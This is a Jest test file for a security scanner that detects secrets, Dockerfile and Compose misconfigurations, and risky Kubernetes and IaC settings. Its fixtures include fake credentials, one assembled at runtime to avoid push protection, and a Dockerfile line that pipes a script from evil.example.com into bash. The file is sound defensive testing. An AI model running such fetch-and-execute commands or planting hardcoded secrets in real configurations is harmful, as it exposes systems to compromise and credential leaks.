const fs = require('fs');
const path = require('path');
const { scanSecrets, maskSecret } = require('../src/analyzer/scanners/secretScanner');
const { scanDockerfile } = require('../src/analyzer/scanners/dockerfileScanner');
const { scanYamlOrCode } = require('../src/analyzer/scanners/yamlCloudScanner');
const { computeSecurityScore, RECOMMENDED_GITIGNORE } = require('../src/analyzer/scanners/scoreCalculator');

// Fake fixtures are assembled at runtime so GitHub push protection does not flag them.
const FAKE_STRIPE = ['sk', 'live', '1234567890abcdefghijklmnop'].join('_');
const FAKE_SLACK = ['https://hooks.slack.com', 'services', 'T00000000', 'B00000000', 'X'.repeat(24)].join('/');

describe('Core Multi-Engine Security Scanners', () => {
  describe('secretScanner', () => {
    test('maskSecret safely masks short, medium, long, and empty secrets', () => {
      expect(maskSecret()).toBe('****');
      expect(maskSecret('')).toBe('****');
      expect(maskSecret('12345678')).toBe('****');
      expect(maskSecret('1234567890')).toBe('1234**7890');
      expect(maskSecret('AKIAIOSFODNN7EXAMPLE')).toBe('AKIA************MPLE');
      expect(maskSecret('abcdefghijklmnopqrstuvwxyz123456')).toBe('abcd************3456');
    });

    test('detects all 11 secret pattern families and masks evidence', () => {
      const sample = [
        '# Commented secret AKIAIOSFODNN7EXAMPLE should be ignored',
        `// Another comment ${FAKE_STRIPE}`,
        '',
        'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE',
        'AWS_SESSION_KEY=ASIAIOSFODNN7EXAMPLE',
        'GEMINI_API_KEY=AIzaSyDummySampleKeyForTestingPurposes12345',
        'OPENAI_API_KEY=sk-proj-1234567890abcdefghijklmnop',
        'GITHUB_TOKEN=ghp_1234567890abcdefghijklmnopqrstuvwxyz',
        `STRIPE_KEY=${FAKE_STRIPE}`,
        '-----BEGIN OPENSSH PRIVATE KEY-----',
        'MONGO_URI=mongodb+srv://admin:SuperSecretPass99@cluster0.example.mongodb.net/app',
        'DATABASE_URL=postgresql://dbuser:DbPass9876@db.internal:5432/prod',
        `SLACK_WEBHOOK=${FAKE_SLACK}`,
        'export JWT_SECRET="hardcoded_jwt_signing_secret_99"',
        'DEBUG=true',
      ].join('\n');

      const findings = scanSecrets(sample, '.env');
      const ruleIds = findings.map((f) => f.ruleId);

      expect(ruleIds).toContain('SEC-AWS-KEY');
      expect(ruleIds).toContain('SEC-GEMINI-KEY');
      expect(ruleIds).toContain('SEC-OPENAI-KEY');
      expect(ruleIds).toContain('SEC-GITHUB-TOKEN');
      expect(ruleIds).toContain('SEC-STRIPE-KEY');
      expect(ruleIds).toContain('SEC-PRIVATE-KEY');
      expect(ruleIds).toContain('SEC-MONGO-URI');
      expect(ruleIds).toContain('SEC-SQL-URI');
      expect(ruleIds).toContain('SEC-SLACK-TOKEN');
      expect(ruleIds).toContain('SEC-GENERIC-SECRET');
      expect(ruleIds).toContain('SEC-DEBUG-FLAG');

      for (const f of findings) {
        expect(f.evidence).not.toContain('SuperSecretPass99');
        expect(f.evidence).not.toContain('hardcoded_jwt_signing_secret_99');
      }
    });

    test('skips safe placeholders and empty inputs', () => {
      const sample = [
        'JWT_SECRET=your_jwt_secret_here',
        'DB_PASSWORD=changeme_please',
        'API_SECRET=${API_SECRET}',
        'SESSION_SECRET=process.env.SESSION_SECRET',
        'ADMIN_PASSWORD=<enter-password>',
      ].join('\n');

      expect(scanSecrets(sample, '.env.example')).toHaveLength(0);
      expect(scanSecrets('', '.env')).toHaveLength(0);
      expect(scanSecrets(null)).toHaveLength(0);
    });
  });

  describe('dockerfileScanner', () => {
    test('detects all Dockerfile misconfigurations (root, unpinned base, remote ADD, curl|bash, missing HEALTHCHECK)', () => {
      const insecureDockerfile = [
        '# Sample insecure Dockerfile',
        'FROM node:latest',
        'FROM ubuntu',
        'WORKDIR /app',
        'ADD https://evil.example.com/agent.tar.gz /opt/',
        'RUN curl -fsSL https://evil.example.com/install.sh | bash',
        'USER root',
        'CMD ["node", "index.js"]',
      ].join('\n');

      const findings = scanDockerfile(insecureDockerfile, 'Dockerfile');
      const ids = findings.map((f) => f.ruleId);

      expect(ids).toContain('DKR-UNPINNED-BASE');
      expect(ids).toContain('DKR-REMOTE-ADD');
      expect(ids).toContain('DKR-PIPE-SHELL');
      expect(ids).toContain('DKR-ROOT-USER');
      expect(ids).toContain('DKR-NO-HEALTHCHECK');
      expect(ids).not.toContain('DKR-NO-USER');
    });

    test('flags missing USER directive when Dockerfile omits USER completely', () => {
      const df = [
        'FROM node:20-alpine',
        'HEALTHCHECK CMD node health.js',
        'CMD ["node", "server.js"]',
      ].join('\n');

      const findings = scanDockerfile(df, 'Dockerfile');
      expect(findings.map((f) => f.ruleId)).toEqual(['DKR-NO-USER']);
    });

    test('detects Docker Compose misconfigurations (privileged, exposed DB/SSH ports, :latest tag)', () => {
      const compose = [
        '# Compose configuration',
        'services:',
        '  db:',
        '    image: postgres:latest',
        '    privileged: true',
        '    ports:',
        '      - "0.0.0.0:5432:5432"',
        '      - "22:22"',
      ].join('\n');

      const findings = scanDockerfile(compose, 'docker-compose.yml');
      const ids = findings.map((f) => f.ruleId);

      expect(ids).toContain('DKR-PRIVILEGED');
      expect(ids).toContain('DKR-EXPOSED-DB-PORT');
      expect(ids).toContain('DKR-LATEST-TAG');
    });

    test('produces zero findings on this repository’s own hardened Dockerfile and docker-compose.yml', () => {
      const repoDockerfile = fs.readFileSync(path.join(__dirname, '..', 'Dockerfile'), 'utf8');
      const repoCompose = fs.readFileSync(path.join(__dirname, '..', 'docker-compose.yml'), 'utf8');

      expect(scanDockerfile(repoDockerfile, 'Dockerfile')).toHaveLength(0);
      expect(scanDockerfile(repoCompose, 'docker-compose.yml')).toHaveLength(0);
    });
  });

  describe('yamlCloudScanner', () => {
    test('detects all 7 IaC / Kubernetes / TLS / CORS rules and ignores comments', () => {
      const manifest = [
        '# 0.0.0.0/0 in comment is ignored',
        '// hostNetwork: true in comment is ignored',
        'cidr_block = "0.0.0.0/0"',
        'Action: "*"',
        'hostNetwork: true',
        'allowPrivilegeEscalation: true',
        'runAsNonRoot: false',
        'rejectUnauthorized: false',
        'origin: "*"',
      ].join('\n');

      const findings = scanYamlOrCode(manifest, 'deployment.yaml');
      const ids = findings.map((f) => f.ruleId);

      expect(ids).toEqual([
        'IAC-OPEN-CIDR',
        'IAC-WILDCARD-IAM',
        'K8S-HOST-NETWORK',
        'K8S-PRIV-ESCALATION',
        'K8S-RUN-AS-ROOT',
        'TLS-DISABLED',
        'CORS-WILDCARD',
      ]);
    });

    test('returns zero findings on hardened Kubernetes manifest', () => {
      const cleanManifest = [
        'apiVersion: apps/v1',
        'kind: Deployment',
        'spec:',
        '  hostNetwork: false',
        '  securityContext:',
        '    runAsNonRoot: true',
        '    allowPrivilegeEscalation: false',
      ].join('\n');

      expect(scanYamlOrCode(cleanManifest, 'deployment.yaml')).toHaveLength(0);
      expect(scanYamlOrCode(null)).toHaveLength(0);
    });
  });

  describe('scoreCalculator', () => {
    test('computes accurate scores and letter grades across all grade boundaries', () => {
      expect(computeSecurityScore()).toEqual({ score: 100, grade: 'A+' });
      expect(computeSecurityScore([{ severity: 'INFO' }])).toEqual({ score: 100, grade: 'A+' });
      expect(computeSecurityScore([{ severity: 'LOW' }, { severity: 'LOW' }])).toEqual({ score: 94, grade: 'A' });
      expect(computeSecurityScore([{ severity: 'HIGH' }, { severity: 'LOW' }])).toEqual({ score: 83, grade: 'B' });
      expect(computeSecurityScore([{ severity: 'CRITICAL' }, { severity: 'MEDIUM' }])).toEqual({ score: 68, grade: 'C' });
      expect(computeSecurityScore([{ severity: 'CRITICAL' }, { severity: 'CRITICAL' }])).toEqual({ score: 50, grade: 'D' });
      expect(
        computeSecurityScore([
          { severity: 'CRITICAL' },
          { severity: 'CRITICAL' },
          { severity: 'HIGH' },
          { severity: 'UNKNOWN' },
        ])
      ).toEqual({ score: 36, grade: 'F' });
      expect(
        computeSecurityScore(Array.from({ length: 10 }, () => ({ severity: 'CRITICAL' })))
      ).toEqual({ score: 0, grade: 'F' });
    });

    test('exports RECOMMENDED_GITIGNORE excluding .env and private key files', () => {
      expect(RECOMMENDED_GITIGNORE).toContain('.env');
      expect(RECOMMENDED_GITIGNORE).toContain('!.env.example');
      expect(RECOMMENDED_GITIGNORE).toContain('*.pem');
    });
  });
});
